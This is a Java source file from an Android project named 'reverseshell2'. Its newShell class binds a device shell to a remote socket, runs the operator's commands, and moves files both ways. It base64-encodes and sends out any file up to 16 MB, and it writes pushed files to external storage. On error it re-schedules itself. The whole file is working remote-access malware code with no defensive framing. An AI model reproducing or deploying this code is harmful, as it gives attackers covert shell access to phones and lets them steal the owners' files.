package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.os.Environment;
import android.util.AndroidRuntimeException;
import android.util.Base64;
import android.util.Log;

import com.example.reverseshell2.functions;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileNotFoundException;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.Socket;

public class newShell {

    static String TAG = "newTAGClass";
    private final Context context;
    private final functions functions;

    public newShell(Context context) {
        this.context = context;
        this.functions = new functions(context);
    }

    public void executeShell(final Socket socket, OutputStream outputStream) throws Exception {
        outputStream.write("----------Starting Shell----------\n".getBytes("UTF-8"));
        outputStream.write("END123\n".getBytes("UTF-8"));
        String cmd = "system/bin/sh";
        Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
        InputStream pi = p.getInputStream(), si = socket.getInputStream();
        OutputStream po = p.getOutputStream(), so = socket.getOutputStream();
        BufferedReader buff1 = new BufferedReader(new InputStreamReader(si));
        BufferedReader buff2 = new BufferedReader(new InputStreamReader(pi));
        String line;
        while (!socket.isClosed()) {
            try {
                while (pi.available() > 0) {
                    StringBuilder b = new StringBuilder();
                    while (buff2.ready()) {
                        line = buff2.readLine();
                        b.append(line).append("\n");
                    }
                    Log.d(TAG, b.toString());
                    so.write(b.toString().getBytes("UTF-8"));
                    so.write("END123\n".getBytes("UTF-8"));
                }
                while (si.available() > 0) {
                    String a = buff1.readLine();
                    if (a == null) {
                        break;
                    }
                    a += "\n";
                    Log.d(TAG, a);
                    if (a.startsWith("putFile")) {
                        String[] data = a.split("\\<");
                        if (data.length >= 4) {
                            String filename = data[1];
                            String fileext = data[2];
                            String encodedString = data[3].replace("END123\n", "");
                            setBase64Data(filename + "." + fileext, encodedString);
                        }
                    } else if (a.startsWith("get ")) {
                        String filepath = a.split(" ")[1].trim();
                        File file = new File(filepath);
                        if (file.exists()) {
                            String full_filename = filepath.substring(filepath.lastIndexOf("/") + 1);
                            String[] file_data = full_filename.split("\\.");
                            String base64_data = getBase64Data(file);
                            if (base64_data == null) {
                                so.write("Cant transfer Large File\nEND123\n".getBytes("UTF-8"));
                            } else {
                                so.write("getFile\nEND123\n".getBytes("UTF-8"));
                                String ext = file_data.length > 1 ? file_data[1] : "bin";
                                so.write((file_data[0] + "|_|" + ext + "|_|" + base64_data + "\nEND123\n").getBytes("UTF-8"));
                            }
                        } else {
                            so.write("File Doesnt Exists\nEND123\n".getBytes("UTF-8"));
                        }
                    } else if (a.startsWith("put ")) {
                        so.write("putFile\nEND123\n".getBytes("UTF-8"));
                    } else {
                        po.write(a.getBytes("UTF-8"));
                    }
                }
                so.flush();
                po.flush();
                Thread.sleep(50);
                try {
                    p.exitValue();
                    break;
                } catch (IllegalThreadStateException expected) {
                    // process still running
                }
            } catch (Exception e) {
                Log.d("service_runner", "shell exception", e);
                functions.jobScheduler(context);
            }
        }
        so.write("Exiting\n".getBytes("UTF-8"));
        so.write("END123\n".getBytes("UTF-8"));
        p.destroy();
    }

    private String getBase64Data(File file) {
        if (!file.exists() || !file.isFile()) {
            return null;
        }
        if (file.length() > 16000000) {
            return null;
        }
        byte[] bytes = new byte[(int) file.length()];
        try (InputStream is = new FileInputStream(file)) {
            int read = 0;
            while (read < bytes.length) {
                int n = is.read(bytes, read, bytes.length - read);
                if (n < 0) {
                    break;
                }
                read += n;
            }
        } catch (IOException e) {
            e.printStackTrace();
            return null;
        }
        try {
            return Base64.encodeToString(bytes, Base64.DEFAULT);
        } catch (AndroidRuntimeException e) {
            e.printStackTrace();
            return null;
        }
    }

    private void setBase64Data(String filename, final String base64Data) {
        File folder = new File(Environment.getExternalStorageDirectory(), "temp");
        if (!folder.exists() && !folder.mkdirs()) {
            folder = new File(context.getExternalFilesDir(null), "temp");
            if (!folder.exists()) {
                folder.mkdirs();
            }
        }
        final File file = new File(folder, filename);
        if (file.exists()) {
            file.delete();
        }
        final File target = file;
        new Thread(() -> {
            try {
                if (target.createNewFile()) {
                    try (FileOutputStream fos = new FileOutputStream(target)) {
                        fos.write(Base64.decode(base64Data, Base64.NO_WRAP));
                    }
                }
            } catch (FileNotFoundException e) {
                e.printStackTrace();
            } catch (IOException e) {
                e.printStackTrace();
            }
        }).start();
        Log.d(TAG, "incoming file: " + target.getAbsolutePath());
    }
}
